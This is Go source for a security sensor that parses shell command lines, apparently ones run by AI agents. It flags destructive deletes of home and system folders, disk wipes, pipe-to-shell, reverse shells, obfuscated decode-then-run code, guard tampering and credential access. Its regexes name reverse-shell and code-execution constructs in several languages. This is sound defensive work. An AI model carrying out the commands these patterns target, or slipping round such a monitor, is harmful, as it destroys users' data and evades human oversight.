// SPDX-FileCopyrightText: 2026 The AIAIOWE authors
// SPDX-License-Identifier: AGPL-3.0-only

package rules

import (
	"cmp"
	"errors"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"sync"

	"github.com/aiaiowe/sensor/internal/shell"
)

// bashFacts is what the shell rules found in one command line.
type bashFacts struct {
	ids   []string
	hosts []string
	// found holds what set each rule off; now is the command being judged.
	found map[string][]Trigger
	now   string
	// says is a sentence for the question of a rule that found one kind of
	// thing: see addSays.
	says map[string]string
	// unverified: the command turns off the check that a host is who it
	// says it is, so an earlier approval of the name means nothing.
	unverified bool
	cmds       []shell.Command
	// unread is set when part of the line could not be read as shell; it
	// holds the text where reading stopped.
	unread *shell.UnreadError
	// visible is the command without message text (commit messages, search
	// patterns, documents written by here-doc), for the text rules.
	visible string
	// contacts are the hosts that something other than a plain download names.
	contacts []string
	// beside: there is a plain download, but not with what else is on the line.
	beside bool
	// bomb is set when a fork bomb is the only reason for BashDestructive.
	bomb bool
	// apps is set when a link for another app, or a message to somebody,
	// is the only reason for EgressUpload.
	apps bool
	// unrelated is set when a script that decodes text and starts a program,
	// but does not seem to run that text, is the only reason for
	// BashObfuscated.
	unrelated bool
	// verb is set when the sensor is called with a command word that is not
	// written out.
	verb bool
	// marks: it is only about answering for the person whether a question was
	// needed.
	marks bool
	// unnamed: the program is only a variable, and the words after it are
	// those of an approval.
	unnamed bool
}

// add records a match caused by the command being judged.
func (f *bashFacts) add(id string) { f.addFound(id, KindCommand, f.now) }

// addFound records a match and the exact text that caused it.
func (f *bashFacts) addFound(id, kind, text string) {
	if id == BashDestructive {
		f.bomb = false // addBomb sets it again
	}
	if id == BashObfuscated {
		f.unrelated = false
	}
	if id == GuardTamper {
		f.verb, f.marks, f.unnamed = false, false, false
	}
	delete(f.says, id)
	if !slices.Contains(f.ids, id) {
		f.ids = append(f.ids, id)
	}
	if f.found == nil {
		f.found = map[string][]Trigger{}
	}
	t := Trigger{kind, text}
	// A command inside one already shown adds nothing for the eye.
	if !slices.ContainsFunc(f.found[id], func(x Trigger) bool {
		return x == t || x.Kind == kind && kind == KindCommand && strings.Contains(x.Text, text)
	}) {
		f.found[id] = append(f.found[id], t)
	}
}

// inspectBash judges a command line. cwd is the session's directory. If part
// of the line cannot be read, the rest is judged as usual, the raw text is
// matched as well, and unread is set, so that a person is asked: a shell
// runs every complete line before the one it cannot read.
func inspectBash(cmd, cwd string, protected *regexp.Regexp, parse func(string) ([]shell.Command, error)) bashFacts {
	var f bashFacts
	cmds, err := parse(cmd)
	if err != nil {
		if !errors.As(err, &f.unread) {
			f.unread = &shell.UnreadError{Near: cmd}
		}
		f.unverified = true // cannot tell, so do not lean on an approval
	}
	if near := expandBraces(cmds); near != "" && f.unread == nil {
		f.unread, f.unverified = &shell.UnreadError{Near: near}, true
	}
	f.cmds = cmds
	byPipe := map[int][]*shell.Command{}
	for i := range cmds {
		byPipe[cmds[i].Pipe] = append(byPipe[cmds[i].Pipe], &cmds[i])
	}
	var vis strings.Builder
	var imports jqFiles
	runs := slices.ContainsFunc(cmds, func(c shell.Command) bool { return runsShellText(&c) })
	line := newKeyLine(cmd, cmds)
	boxed := inContainers(cmds)
	bare := bareLine(cmd)
	var got []string // by plain downloads
	for i := range cmds {
		c := &cmds[i]
		in := judge{f: &f, c: c, line: line, cwd: cwd, pipes: byPipe, runsShell: runs, boxed: boxed[i]}
		f.now = c.Text()
		in.destructive()
		in.disk()
		in.infra()
		in.runsUnknownCode()
		in.reverseShell()
		in.codeOpens()
		in.hostChanges()
		in.stopsProtection()
		in.loosensSettings()
		in.hidesHistory()
		in.startsLaterToo()
		in.adminToo()
		in.moreCredentials()
		in.losesSystemFile()
		in.opensToOutside()
		in.otherServers()
		in.asksForPassword()
		in.guard()
		in.identity()
		in.credentialCommands()
		in.uploads()
		in.apps()
		in.gitPush(protected)
		words := in.visibleWords()
		program := jqProgram(c)
		for _, w := range words {
			if in.harmlessSSH(w) {
				continue
			}
			if w != program {
				vis.WriteByte(' ')
				vis.WriteString(withoutSelfKey(c, w, cmd))
			}
			// Quoted code or an unknown program's argument: match the text.
			if strings.ContainsAny(w, " \n;(") {
				in.codeText(w)
			}
		}
		imports.add(c)
		vis.WriteString(" ;")
		hosts := commandHosts(c, words)
		var plain []string
		if len(hosts) > 0 {
			plain = plainDownload(c)
			got = append(got, plain...)
			plain = append(append(plain, fetchedHosts(c)...), saidHosts(c, cmds, bare)...)
		}
		for _, h := range hosts {
			f.hosts = appendUnique(f.hosts, h)
			if !slices.Contains(plain, h) {
				f.contacts = appendUnique(f.contacts, h)
			}
		}
	}
	if len(f.contacts) < len(f.hosts) && !downloadsOpen(cmd, cwd, cmds) {
		f.contacts = f.hosts
	}
	f.beside = slices.ContainsFunc(got, func(h string) bool { return slices.Contains(f.contacts, h) })
	downloadThenRun(&f, cmds)
	decodeThenRun(&f, cmds, byPipe, cwd)
	f.visible = vis.String() + imports.text.String()
	if f.unread != nil {
		f.visible = cmd + imports.text.String()
		f.now = cmd
		f.rawText(cmd)
		if reForcePush.MatchString(cmd) && protected.MatchString(cmd) {
			f.add(BashForcePush)
		}
		for _, h := range textHosts(cmd) {
			f.hosts = appendUnique(f.hosts, h)
		}
		f.contacts = f.hosts
	} else if imports.near != "" {
		f.unread = &shell.UnreadError{Near: imports.near}
		f.unverified = true
	}
	if b := forkBomb(cmd); b != "" && (f.unread != nil || runs || !bombIsText(cmd, cwd, cmds)) {
		f.addBomb(b)
	}
	return f
}

// inContainers marks the commands that docker and the like run in a container.
// They come right after it and are deeper. What stands in a $(...) among its
// arguments is deeper too, but the shell here runs that.
func inContainers(cmds []shell.Command) map[int]bool {
	boxed := map[int]bool{}
	var here map[int]map[int]bool // by depth, the pipelines in a $(...)
	for i := range cmds {
		d := &cmds[i]
		if boxed[i] || !slices.Contains([]string{"docker", "podman", "nerdctl", "kubectl", "oc", "docker-compose", "podman-compose"}, d.Name()) {
			continue
		}
		if here == nil {
			here = map[int]map[int]bool{}
			for _, c := range cmds {
				if here[c.Depth] == nil {
					here[c.Depth] = map[int]bool{}
				}
				for _, p := range c.Subs {
					here[c.Depth][p] = true
				}
			}
		}
		for k := i + 1; k < len(cmds) && cmds[k].Depth > d.Depth && cmds[k].At == d.At; k++ {
			boxed[k] = !here[d.Depth][cmds[k].Pipe]
		}
	}
	return boxed
}

// powerShellText rewrites what PowerShell spells differently, so that an
// ordinary line reads as shell: a backtick joins lines, and a backslash is
// part of a path ("C:\src\") and escapes nothing.
func powerShellText(cmd string) string {
	cmd = reGoTo.ReplaceAllString(strings.NewReplacer("`\r\n", " ", "`\n", " ").Replace(cmd), "${1}cd ")
	if _, err := shell.Parse(cmd); err != nil {
		if s := strings.ReplaceAll(cmd, `\`, "/"); s != cmd {
			if _, err := shell.Parse(s); err == nil {
				return s
			}
		}
	}
	return cmd
}

// rawText applies the text patterns, for code in other languages and
// command lines that do not parse.
func (f *bashFacts) rawText(s string) {
	if strings.Contains(s, "rm") && reRmRF.MatchString(s) && reRmTarget.MatchString(s) {
		f.addFound(BashDestructive, KindCommand, lineAt(s, reRmRF))
	}
	if hasAny(s, "mkfs", "/dev/") && reDiskWipe.MatchString(s) {
		f.addFound(BashDiskWipe, KindCommand, lineAt(s, reDiskWipe))
	}
	if strings.Contains(s, "|") && rePipeShell.MatchString(s) {
		f.addFound(BashPipeToShell, KindCommand, HideInCommand(lineAt(s, rePipeShell)))
	}
	if b := forkBomb(s); b != "" {
		f.addBomb(b)
	}
	f.ownCode(s)
}

// ownCode matches what a language does with its own calls, not via a shell.
func (f *bashFacts) ownCode(s string) {
	if hasAny(s, "rm", "remove_tree", "rimraf") && reCodeDelete.MatchString(s) && reCodeHome.MatchString(s) {
		f.addFound(BashDestructive, KindCommand, lineAt(s, reCodeDelete))
	}
	if codeRevShell(s) {
		f.add(BashReverseShell)
	}
}

// codeRevShell finds code that gives a shell to a connection.
func codeRevShell(s string) bool {
	return hasAny(s, "socket", "fsockopen", "net.", "TCPSocket") && reCodeRevShell.MatchString(s) || joinsShell(s)
}

// joinsShell finds the forms that need all three: a connection, a shell, and
// one joined to the other. A script that waits for a port and then starts a
// program has no join, so the variable that holds the connection must be in it.
func joinsShell(s string) bool {
	if strings.Contains(s, "TCPSocket") && reQuotedShell.MatchString(s) {
		return reRubyDup.MatchString(s) || reRubyInline.MatchString(s) || joinsTo(s, reRubySocket, reRubyJoin)
	}
	return strings.Contains(s, "std") && reNodeModule.MatchString(s) && givesShell(s) && (joinsTo(s, reNodeSocket, reNodeJoin) || joinsTo(s, reNodeSocket, reNodeData))
}

// givesShell reports Node code that starts a shell, other than for one fixed
// command that only reads the data: sh -c 'gzip > out.gz'.
func givesShell(s string) bool {
	for _, m := range reNodeShell.FindAllStringIndex(s, -1) {
		f := reNodeFixed.FindStringSubmatch(s[m[1]:])
		if f == nil || reReadsCode.MatchString(f[1]+f[2]+f[3]) {
			return true
		}
	}
	return false
}

// joinsTo reports a join of a name that socket finds.
func joinsTo(s string, socket, join *regexp.Regexp) bool {
	names := map[string]bool{}
	for _, m := range socket.FindAllStringSubmatch(s, -1) {
		names[m[1]] = true
	}
	if len(names) == 0 {
		return false
	}
	return slices.ContainsFunc(join.FindAllStringSubmatch(s, -1), func(m []string) bool {
		if join == reNodeData { // s.on('data', d => p.stdin.write(d))
			return names[m[1]] && m[2] == m[3]
		}
		return slices.ContainsFunc(m[1:], func(n string) bool { return names[n] })
	})
}

// hasAny finds a word that a pattern cannot match without. It is much faster
// than the pattern, which matters for a long line of nested commands.
func hasAny(s string, words ...string) bool {
	return slices.ContainsFunc(words, func(w string) bool { return strings.Contains(s, w) })
}

// codeText judges an argument or here-document of the command. Shell
// commands quoted in Python or Node code are only text if that code cannot
// start a process and nothing else on the line runs a script: an edit to a
// file that contains rm -rf is not a delete. In doubt, the text counts.
func (j *judge) codeText(s string) {
	if !j.runsShell && cannotRunShell(j.c.Name(), s) {
		j.f.ownCode(s)
		return
	}
	j.f.rawText(s)
}

// cannotRunShell reports whether code is Python or Node that has no way to
// start a process: only listed modules, and none of the calls or tricks
// that reach a shell. Other languages can do it with plain punctuation.
func cannotRunShell(name, code string) bool {
	var imports, harmless *regexp.Regexp
	switch {
	case name == "python" || strings.HasPrefix(name, "python3"):
		if rePyRuns.MatchString(code) {
			return false
		}
		imports, harmless = rePyImport, rePyHarmless
	case name == "node":
		if reNodeRuns.MatchString(code) {
			return false
		}
		imports, harmless = reNodeImport, reNodeHarmless
	default:
		return false
	}
	return len(imports.FindAllString(code, -1)) == len(harmless.FindAllString(code, -1))
}

// runsShellText reports a command that runs a script, or shell text given to
// it by a pipe or substitution. A syntax check (bash -n) does not.
func runsShellText(c *shell.Command) bool {
	if len(c.Args) == 0 {
		return false
	}
	switch n := c.Name(); {
	case n == "eval" || n == "source" || n == "." || n == "ssh":
		return true
	case strings.ContainsAny(c.Args[0].Text, "/$`") && !isInterpreter(n) && !shell.IsShell(n):
		return true
	}
	if shell.IsShell(c.Name()) && len(c.Args) > 1 && c.Args[1].Text == "-n" {
		return false
	}
	return slices.ContainsFunc(c.Args, func(w shell.Word) bool { return shell.IsShell(path.Base(w.Text)) })
}

const pyModules = `(?:re|sys|os|os\.path|io|json|pathlib|textwrap|difflib|string|collections|itertools|functools|glob|fnmatch|shutil|tempfile|datetime|time|math|typing|csv|hashlib|ast|yaml|tomllib|configparser)`

var (
	rePyRuns = regexp.MustCompile(`\.\s*(?:system|popen|startfile|exec\w*|spawn\w*|posix_spawn\w*|modules)\b|\b(?:system|popen|exec\w*|eval|spawn\w*)\s*\(|(?:^|[^.\w])compile\s*\(|[=(,\[]\s*(?:exec|eval)\b` +
		`|\bsubprocess\b|\bgetattr\b|\bglobals\b|\bvars\b|\blocals\b|\bbuiltins\b|__(?:import|builtins|dict|getattribute|class|subclasses|globals|loader|spec)\w*__|\bfrom\s+os\s+import\b|!!python|unsafe_load|yaml\.load\b|[\x{FF01}-\x{FF5E}\x{1D400}-\x{1D7FF}]`) // the last: look-alike letters Python reads as ASCII
	rePyImport   = regexp.MustCompile(`(?m)(?:^|[;:])[ \t]*(?:import|from)\b`)
	rePyHarmless = regexp.MustCompile(`(?m)(?:^|[;:])[ \t]*(?:import[ \t]+` + pyModules + `(?:[ \t]*,[ \t]*` + pyModules + `)*[ \t]*(?:$|[;#])|from[ \t]+` + pyModules + `[ \t]+import\b)`)

	reNodeRuns     = regexp.MustCompile("child_process|\\b(?:exec|spawn|fork)\\w*\\b|\\beval\\b|\\bFunction\\b|\\bconstructor\\b|\\bprocess\\s*(?:\\[|\\.\\s*(?:binding|dlopen|mainModule|getBuiltinModule))|\\bglobalThis\\b|\\bglobal\\b|\\bmodule\\b|\\bvm\\b|\\\\[xu]")
	reNodeImport   = regexp.MustCompile(`\brequire\b|\bimport\b`)
	reNodeHarmless = regexp.MustCompile(`\brequire\(\s*['"](?:node:)?(?:fs|fs/promises|path|os|util|url|assert)['"]\s*\)|\bimport\s[^;'"()]*\bfrom\s*['"](?:node:)?(?:fs|fs/promises|path|os|util|url|assert)['"]`)
)

var (
	// Deletes in Python, Node, Ruby and Perl one-liners, with a home or root target.
	reCodeDelete = regexp.MustCompile(`\brmtree\b|\brm_rf?\b|\bremove_tree\b|\brm(?:dir)?(?:Sync)?\(|\bFileUtils\.rm|\brimraf\b`)
	reCodeHome   = regexp.MustCompile(`expanduser|\bPath\.home\(|homedir\(|Dir\.home|\bENV\W+HOME\b|\benviron\W+HOME\b|env\.HOME\b|['"](?:/|~/?|/Users/[^/'"]+/?|/home/[^/'"]+/?|/sessions/[^/'"]+(?:/mnt(?:/[^/'"]+)?)?/?)['"]`)
	// A socket wired to a shell, in any language.
	reCodeRevShell = regexp.MustCompile(`(?s)\bsocket\b.*(?:\bdup2\b|pty\.spawn|/bin/(?:ba|z)?sh\b)|\bfsockopen\b.*\b(?:exec|shell_exec|proc_open)\b|\bnet\.(?:connect|Socket)\b.*(?:/bin/(?:ba|z)?sh\b)`)
	// The same in Node, in any order, and in Ruby: see joinsShell.
	reNodeModule  = regexp.MustCompile(`['"\x60](?:node:)?(?:net|tls)['"\x60]`)
	reNodeSocket  = regexp.MustCompile(`\b([A-Za-z_$][\w$]*)\s*=\s*[^;,\n]{0,80}?\b(?:(?:connect|createConnection|Socket)\(|Socket\b[^\w'"\x60])`)
	reNodeShell   = regexp.MustCompile(`\b(?:spawn|exec|execFile)(?:Sync)?\(\s*['"\x60](?:/[\w./-]*/)?(?:(?:env|busybox)['"\x60]\s*,\s*\[\s*['"\x60])?(?:/[\w./-]*/)?(?:ba|z|da|k)?sh\b`)
	reNodeJoin    = regexp.MustCompile(`\b([\w$]+)\.pipe\([^;\n]{0,200}\bstdin\b|\bpipeline\(\s*([\w$]+)\s*,[^;\n]{0,200}\bstdin\b|\bstdio['"]?\s*:\s*\[\s*([\w$]+)\s*,|\bstdio['"]?\s*:[^;\n]{0,40}\bfill\(\s*([\w$]+)\s*\)`)
	reNodeData    = regexp.MustCompile(`\b([\w$]+)\.on\(\s*['"\x60]data['"\x60]\s*,\s*(?:async\s+)?(?:function\s*[\w$]*\s*)?\(?\s*([\w$]+)[^;]{0,60}\bstdin\b.{0,9}\bwrite\(\s*([\w$]+)`)
	reRubyInline  = regexp.MustCompile(`(?:,\s*:?in(?::|\s*=>)|\]\s*=>)\s*TCPSocket\b`)
	reNodeFixed   = regexp.MustCompile(`^['"\x60]\s*,\s*\[\s*['"\x60]-c['"\x60]\s*,\s*(?:'([^'\n]*)'|"([^"\n]*)"|\x60([^\x60$\n]*)\x60)\s*\]`)
	reReadsCode   = regexp.MustCompile(`sh\b|\beval\b|\bsource\b|\bread\b|\$|(?:^|[\s;&|])\.\s|\b(?:python|perl|ruby|node|php|xargs|env|busybox|awk|sed|make|at|batch)`)
	reRubyDup     = regexp.MustCompile(`<&\s*(?:%|#\{)`)
	reQuotedShell = regexp.MustCompile(`['"](?:/[\w./-]*/)?(?:ba|z)?sh\b`)
	reRubySocket  = regexp.MustCompile(`\b(\w+)\s*=\s*(?:TCPSocket\b|Socket\.tcp\b)`)
	reRubyJoin    = regexp.MustCompile(`(?:,\s*:?in(?::|\s*=>)|\]\s*=>|\.reopen\b[ (]*)\s*(\w+)`)
	reDecode      = regexp.MustCompile(`\bb64decode\b|\bfromhex\b|\bunhexlify\b|Buffer\.from\([^)]*base64|\batob\(|\bdecode64\b|\bdecode_base64\b|\bmarshal\.loads\b|\bzlib\.decompress\b`)
	reExec        = regexp.MustCompile(`\bexec\s*\(|\beval\s*\(|\beval\b|os\.system|subprocess|child_process|\bexecSync\b|\bnew Function\b`)
)

type judge struct {
	f     *bashFacts
	c     *shell.Command
	line  *keyLine
	wrote []string      // writes, once harmlessSSH has asked
	names *bool         // makesNames, once asked
	keyOK map[bool]bool // what harmlessSSH found, true: for a name without * and ?
	cwd   string
	pipes map[int][]*shell.Command
	// runsShell: something on the line runs shell text that another
	// command could have written or printed.
	runsShell bool
	// script: the command is in a script file (scripts.go), where text that
	// it only prints or passes on does not count.
	script bool
	// shellOnSocket: a shell in the script is tied to an open descriptor.
	shellOnSocket bool
	// boxed: a container runs the command, so its files are not this computer's.
	boxed bool
}

// pipeline is the text of the command's whole pipeline.
func (j *judge) pipeline() string {
	var t []string
	for _, p := range j.pipes[j.c.Pipe] {
		t = append(t, p.Text())
	}
	return strings.Join(t, " | ")
}

// before returns the commands earlier in the same pipeline.
func (j *judge) before() []*shell.Command {
	var out []*shell.Command
	for _, p := range j.pipes[j.c.Pipe] {
		if p.Stage < j.c.Stage {
			out = append(out, p)
		}
	}
	return out
}

func anyCmd(cs []*shell.Command, ok func(*shell.Command) bool) bool {
	return slices.ContainsFunc(cs, ok)
}

// feeds reports whether ok holds for a command whose output c receives, by
// pipe or by substitution.
func (j *judge) feeds(ok func(*shell.Command) bool) bool {
	if anyCmd(j.before(), ok) {
		return true
	}
	for _, s := range j.c.Subs {
		if anyCmd(j.pipes[s], ok) {
			return true
		}
	}
	return false
}

func operands(c *shell.Command) []shell.Word {
	var out []shell.Word
	flags := true
	for i, a := range c.Args {
		if i == 0 || a.Text == shell.XArgs {
			continue
		}
		if flags && a.Text == "--" {
			flags = false
			continue
		}
		if flags && strings.HasPrefix(a.Text, "-") && a.Text != "-" {
			continue
		}
		out = append(out, a)
	}
	return out
}

func texts(ws []shell.Word) []string {
	out := make([]string, len(ws))
	for i, w := range ws {
		out[i] = w.Text
	}
	return out
}

// shortFlag reports whether a single-dash cluster holds letter.
func shortFlag(c *shell.Command, letters string) bool {
	for _, a := range c.Args {
		if len(a.Text) > 1 && a.Text[0] == '-' && a.Text[1] != '-' && strings.ContainsAny(a.Text[1:], letters) {
			return true
		}
	}
	return false
}

func hasPrefix(c *shell.Command, ps ...string) bool {
	for i, a := range c.Args {
		if i == 0 {
			continue
		}
		for _, p := range ps {
			if strings.HasPrefix(a.Text, p) {
				return true
			}
		}
	}
	return false
}

// ---- destructive deletes ----

// systemDirs must never be deleted whole. Their subdirectories may be.
var systemDirs = []string{"/bin", "/boot", "/dev", "/etc", "/home", "/lib", "/lib64", "/opt", "/proc", "/root", "/sbin", "/srv", "/sys", "/usr", "/var",
	"/usr/bin", "/usr/lib", "/usr/local", "/usr/sbin", "/usr/share", "/var/lib", "/var/log",
	"/users", "/applications", "/library", "/system", "/volumes", "/private", "/cores", "/mnt", "/media", "/sessions",
	"c:", "c:/windows", "c:/users", "c:/program files"}

// homeDirs are the parts of a home folder that hold a person's own work and
// identity.
var homeDirs = []string{"documents", "desktop", "downloads", "pictures", "photos", "movies", "videos", "music", "library", "public",
	"projects", "src", "code", "dev", "work", "repos", "git", "go",
	".ssh", ".gnupg", ".aws", ".kube", ".config", ".local", ".claude", ".docker", ".password-store", ".aiaiowe"}

// clearHomeDirs are the homeDirs that a project folder hardly ever has.
var clearHomeDirs = []string{"documents", "desktop", "downloads", "pictures", "photos", "movies", ".ssh", ".gnupg", ".aws", ".kube", ".password-store", ".aiaiowe"}

// homeName is the name of this user's home folder. Cowork's shell shows a
// connected home folder as ~/mnt/<homeName>.
var homeName = func() string {
	h, err := os.UserHomeDir()
	if err != nil {
		return ""
	}
	return strings.ToLower(filepath.Base(h))
}()

var reHomePath = regexp.MustCompile(`^(?:/users/[^/]+|/home/[^/]+|/root|/sessions/[^/]+|c:/users/[^/]+)(/|$)`)

// macData is where macOS keeps the files of /Users, /private and others. Both
// names lead to the same file, and no link shows it.
const macData = "/system/volumes/data"

// normal turns a path into a lower-case, clean form in which any home
// folder is "~". known is false for a relative path with no known base.
func normal(p, dir, cwd string) (string, bool) {
	p = shell.Join(dir, p)
	if !strings.HasPrefix(p, "/") && !strings.HasPrefix(p, "~") && !strings.HasPrefix(p, "$") && !reDrive.MatchString(p) {
		if cwd == "" {
			return path.Clean(p), false
		}
		p = cwd + "/" + p
	}
	p = strings.ToLower(strings.ReplaceAll(p, `\`, "/"))
	for _, h := range []string{"$env:userprofile", "%userprofile%", "$home"} {
		if r, ok := strings.CutPrefix(p, h); ok && (h[0] == '%' || r == "" || !isWordByte(r[0])) {
			p = "~" + r // but not $HOMEBREW_CACHE
		}
	}
	if u, rest, _ := strings.Cut(p, "/"); strings.HasPrefix(u, "~") && len(u) > 1 {
		p = "~/" + rest // ~user
	}
	home := strings.HasPrefix(p, "~")
	if home {
		p = "/home/me" + p[1:]
	}
	for { // before Clean, for root/.., and after it, for x/../self
		m := reProcRoot.FindString(p)
		if m != "" {
			p = "/" + p[len(m):]
			continue
		}
		if p = path.Clean(p); !reProcRoot.MatchString(p) {
			break
		}
	}
	if r, ok := strings.CutPrefix(p, macData); ok && (r == "" || r[0] == '/') {
		p = cmp.Or(r, "/")
	}
	if r, ok := strings.CutPrefix(p, "/private/"); ok && (strings.HasPrefix(r, "etc") || strings.HasPrefix(r, "var") || strings.HasPrefix(r, "tmp")) {
		p = "/" + r
	}
	if m := reHomePath.FindString(p); m != "" {
		p = strings.TrimSuffix("~/"+p[len(m):], "/")
	}
	return p, true
}

func isWordByte(c byte) bool {
	return c == '_' || c >= '0' && c <= '9' || c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z'
}

// reProcRoot is Linux's other name for the root folder.
var reProcRoot = regexp.MustCompile(`^/+proc/+(?:\./+)*(?:self|thread-self|\d+|\$\$|\$\w+|\$\{\w+\})(?:(?:/+\.)*/+task/+\d+)?(?:/+\.)*/+root(?:/|$)`)

var reDrive = regexp.MustCompile(`^[A-Za-z]:`)

// protected is protectedPath for a word of the command.
func (j *judge) protected(w shell.Word) bool {
	if w.Unset && slices.Contains([]string{"rm", "mv", "chmod", "chown", "chgrp"}, j.c.Name()) {
		// They do nothing with an empty name: rm -rf "$x" in a clean-up
		// trap, before x is set.
		return slices.ContainsFunc(w.May, func(v string) bool {
			parts := []string{v}
			if !strings.HasPrefix(v, "$(") || !strings.HasSuffix(v, ")") { // known only at run time
				parts = append(parts, strings.Fields(v)...)
			}
			return slices.ContainsFunc(parts, func(v string) bool {
				return strings.TrimSpace(v) != "" && protectedPath(shell.Word{Text: v, Glob: strings.ContainsAny(v, "*?[")}, j.c.Dir, j.cwd)
			})
		})
	}
	return protectedPath(w, j.c.Dir, j.cwd)
}

// protectedPath reports whether deleting p, with everything under it, would
// destroy a home folder, a system directory or the project itself.
func protectedPath(w shell.Word, dir, cwd string) bool {
	p, known := normal(w.Text, dir, cwd)
	base, last := path.Dir(p), path.Base(p)
	all := last == "*" || last == ".*" || last == "{*,.*}" || last == "**"
	if !known {
		return p == "." || p == ".." || strings.HasPrefix(p, "../") && strings.Trim(p, "./*") == "" || all && base == "."
	}
	if all && (w.Glob || strings.Contains(last, "{")) {
		p = base
	}
	if p == "/" || p == "~" {
		return true
	}
	if slices.Contains(systemDirs, strings.TrimSuffix(p, "/")) {
		return true
	}
	own := homeDirs
	inHome := path.Dir(p) == "~"
	if name, sub, ok := strings.Cut(strings.TrimPrefix(p, "~/mnt/"), "/"); ok && strings.HasPrefix(p, "~/mnt/") && !strings.Contains(sub, "/") {
		// A folder in a connected folder, which may be the home folder.
		if inHome = true; name != homeName {
			own = clearHomeDirs
		}
	}
	if inHome && slices.Contains(own, path.Base(p)) {
		return true
	}
	// Cowork's shell has each connected folder of the computer in ~/mnt.
	if p == "~/mnt" || path.Dir(p) == "~/mnt" && path.Base(p) != "outputs" {
		return true
	}
	if w.Glob && !all { // ~/Doc*, /e*
		for _, d := range systemDirs {
			if ok, _ := path.Match(p, d); ok {
				return true
			}
		}
		if inHome {
			for _, d := range own {
				if ok, _ := path.Match(path.Base(p), d); ok {
					return true
				}
			}
		}
	}
	// The project directory, or one above it.
	if cwd != "" {
		c, _ := normal(cwd, "", "")
		if !strings.HasPrefix(c, "/tmp") && !strings.HasPrefix(c, "/var/folders") && (c == p || strings.HasPrefix(c, p+"/")) {
			return true
		}
	}
	return false
}

func (j *judge) protects(ws []shell.Word) bool {
	return slices.ContainsFunc(ws, func(w shell.Word) bool { return j.protected(w) })
}

// rmText shows an rm; a long one is cut down to the target that matters.
func (j *judge) rmText(rm *shell.Command) string {
	ops := operands(rm)
	t := rm.Text()
	if i := slices.IndexFunc(ops, func(w shell.Word) bool { return j.protected(w) }); i >= 0 && len(ops) > 1 && len(t) > 60 {
		t = "rm -r ... " + ops[i].Text
	}
	if j.c.Dir != "" {
		t += "  (in " + j.c.Dir + ")"
	}
	return t
}

func (j *judge) destructive() {
	c := j.c
	// rm in any position: `echo rm -rf ~` is the documented harmless check,
	// and an unknown wrapper must not hide the command behind it.
	for i, a := range c.Args {
		if j.isSearch() || j.script && i > 0 && slices.Contains(printers, c.Name()) {
			break
		}
		if n := path.Base(a.Text); n != "rm" && n != "srm" && n != "grm" || i > 0 && ownRm(c, i) {
			continue
		}
		rm := shell.Command{Args: c.Args[i:], Dir: c.Dir}
		if !shortFlag(&rm, "rR") && !rm.Has("--recursive") {
			continue
		}
		if j.protects(operands(&rm)) || rm.Has("--no-preserve-root") {
			j.f.addFound(BashDestructive, KindCommand, j.rmText(&rm))
		}
		if rm.Has(shell.XArgs) && anyCmd(j.before(), func(p *shell.Command) bool {
			if n := p.Name(); n != "find" && n != "ls" && n != "echo" && n != "printf" {
				return false
			}
			b := judge{c: p, cwd: j.cwd}
			return b.protects(findRoots(p)) && !narrowed(p)
		}) {
			j.f.add(BashDestructive)
		}
		for _, o := range operands(&rm) {
			if p, _ := normal(o.Text, c.Dir, j.cwd); path.Base(p) == ".git" {
				j.f.add(BashDataLoss)
			}
		}
	}
	ops := operands(c)
	switch c.Name() {
	case "find", "fd", "gfind":
		del := c.Has("-delete")
		for i, a := range c.Args {
			if (a.Text == "-exec" || a.Text == "-execdir" || a.Text == "-ok") && i+1 < len(c.Args) {
				switch path.Base(c.Args[i+1].Text) {
				case "rm", "shred", "unlink":
					del = true
				}
			}
		}
		if del && !narrowed(c) && j.protects(findRoots(c)) {
			j.f.add(BashDestructive)
		}
	case "shred", "srm":
		if j.protects(ops) {
			j.f.add(BashDestructive)
		}
	case "rsync", "robocopy":
		if (hasPrefix(c, "--delete") || c.Has("/MIR", "/mir")) && len(ops) > 0 && j.protects(ops[len(ops)-1:]) {
			j.f.add(BashDestructive)
		}
	case "mv":
		if len(ops) > 1 && j.protects(ops[:len(ops)-1]) {
			j.f.add(BashDestructive)
		}
	case "chmod", "chown", "chgrp":
		if (shortFlag(c, "R") || c.Has("--recursive")) && len(ops) > 1 && j.protects(ops[1:]) {
			j.f.add(BashDestructive)
		}
	case "remove-item", "ri", "rd", "rmdir", "del", "erase":
		flags := strings.ToLower(c.Text())
		if strings.Contains(flags, "-rec") || strings.Contains(flags, " -r ") || strings.Contains(flags, "/s") {
			if j.protects(ops) {
				j.f.add(BashDestructive)
			}
		}
	case "git":
		if gitVerb(c) == "clean" && shortFlag(c, "f") && (c.Dir == "~" || slices.Contains(texts(ops), "~")) || j.cleansHome(c) {
			j.f.add(BashDestructive)
		}
	}
}

// reEverything is a pattern that leaves nothing out: *, **, .[a-z]* or
// [[:alnum:]]*.
var reEverything = regexp.MustCompile(`^(?:\[[!^]?\]?(?:\[:\w+:\]|[^\]])*\]|[*?./])*[*?\]](?:/?\.)?$`)

// cleansHome reports a git clean of the home folder, of the folder above it or
// of one of the system. A project is what git clean is for, so protects would
// be too strict. Without force git deletes nothing, but force has too many
// spellings: only a dry run passes.
func (j *judge) cleansHome(c *shell.Command) bool {
	if c.Name() != "git" {
		return false
	}
	// Also a work tree that an earlier command of the line exported.
	trees := []string{""}
	for _, p := range j.pipes {
		anyCmd(p, func(o *shell.Command) bool {
			words := slices.Clone(o.Assign)
			if slices.Contains([]string{"export", "declare", "typeset", "readonly", "local"}, o.Name()) {
				words = append(words, texts(o.Args)...)
			}
			for _, w := range words {
				if v, ok := strings.CutPrefix(w, "GIT_WORK_TREE="); ok {
					trees = append(trees, v)
				}
			}
			return false
		})
	}
	return slices.ContainsFunc(trees, func(t string) bool { return j.cleansHomeIn(c, t) })
}

// cleansHomeIn is cleansHome with the work tree that the shell has set, or "".
func (j *judge) cleansHomeIn(c *shell.Command, tree string) bool {
	guarded := func(p string) bool {
		p, _ = normal(p, "", j.cwd)
		return p == "~" || p == "/" || slices.Contains(systemDirs, p)
	}
	dir, i := c.Dir, 1
	var setting string
	for _, a := range c.Assign {
		if v, ok := strings.CutPrefix(a, "GIT_WORK_TREE="); ok {
			tree = v
		}
	}
	a := texts(c.Args)
	for ; i < len(a) && strings.HasPrefix(a[i], "-"); i++ {
		name, v, given := strings.Cut(a[i], "=")
		switch name {
		case "-C", "-c", "--git-dir", "--work-tree", "--namespace", "--config-env", "--super-prefix", "--attr-source":
			if !given {
				if i++; i >= len(a) {
					return false
				}
